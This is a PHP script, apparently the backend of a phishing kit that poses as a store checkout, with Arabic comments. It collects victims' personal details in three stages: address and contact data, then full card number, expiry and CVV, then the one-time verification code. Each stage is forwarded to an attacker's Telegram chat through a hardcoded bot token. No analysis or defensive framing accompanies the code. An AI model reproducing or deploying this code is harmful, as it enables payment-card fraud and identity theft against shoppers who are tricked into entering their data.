<?php
header('Content-Type: application/json; charset=utf-8');

$inputJSON = file_get_contents('php://input');
$data = json_decode($inputJSON, true);

if (!$data) {
    echo json_encode(['success' => false]);
    exit;
}

$botToken = '8702844662:AAH3h4t3zKUjLb6BSFyO_slv9lizWgIZb94'; 
$chatId = '7230842709';
$message = "";

// الحزمة الأولى: بيانات العميل من index (أو المتجر)
if (isset($data['customer'])) {
    $order_id = 'ORD-' . rand(10000, 99999);
    $c = $data['customer'];

  
    $message .= "🆔 *رقم الطلب:* `#" . $order_id . "`\n\n";
    $message .= "👤 *معلومات العميل:*\n";
    $message .= "▫️ الاسم: " . htmlspecialchars($c['fullName']) . "\n";
    $message .= "📱 الهاتف: " . htmlspecialchars($c['phone']) . "\n";
    $message .= "📧 البريد: " . htmlspecialchars($c['email']) . "\n";
    $message .= "🏙️ المدينة: " . htmlspecialchars($c['city']) . "\n";
    $message .= "📮 الرمز البريدي: " . htmlspecialchars($c['zipCode']) . "\n";
    $message .= "📍 العنوان: " . htmlspecialchars($c['street']) . " - شقة: " . htmlspecialchars($c['apartment']) . "\n\n";

    if (isset($data['items'])) {
        $message .= "🛍️ *المنتجات:*\n";
        foreach ($data['items'] as $item) {
            $message .= "▪️ " . htmlspecialchars($item['name']) . " (الكمية: " . $item['qty'] . " | السعر: " . $item['total'] . " ر.س)\n";
        }
        $message .= "\n💰 الإجمالي: " . $data['total'] . " ر.س";
    }

    sendTelegram($botToken, $chatId, $message);
    echo json_encode(['success' => true, 'order_id' => $order_id]);
    exit;
}

// الحزمة الثانية: بيانات البطاقة من vio.html
if (isset($data['card'])) {
    $order_id = $data['order_id'] ?? 'ORD-00000';
    $card = $data['card'];

    $message  = "💳 *معلومات الدفع - البطاقة (الحزمة 2)* \n";
    $message .= "▫️ اسم الحامل: " . htmlspecialchars($card['cardName']) . "\n";
    $message .= "▫️ رقم البطاقة: `" . htmlspecialchars($card['cardNumber']) . "`\n";
    $message .= "▫️ تاريخ الانتهاء: " . htmlspecialchars($card['expireDate']) . "\n";
    $message .= "▫️ رمز الأمان (CVV): " . htmlspecialchars($card['cvv']) . "\n";

    sendTelegram($botToken, $chatId, $message);
    echo json_encode(['success' => true]);
    exit;
}

// الحزمة الثالثة: رمز التحقق من OTB.html
if (isset($data['otp'])) {
    $order_id = $data['order_id'] ?? 'ORD-00000';
    $otp = $data['otp'];

    $message  = "🔑 *رمز التحقق OTP (الحزمة 3)* \n";
    $message .= "▫️ الرمز المدخل: `" . htmlspecialchars($otp) . "`\n";

    sendTelegram($botToken, $chatId, $message);
    echo json_encode(['success' => true]);
    exit;
}

function sendTelegram($token, $chat_id, $text) {
    $url = "https://api.telegram.org/bot{$token}/sendMessage";
    $postData = [
        'chat_id' => $chat_id,
        'text' => $text,
        'parse_mode' => 'Markdown'
    ];
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $postData);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_exec($ch);
    curl_close($ch);
}
?>
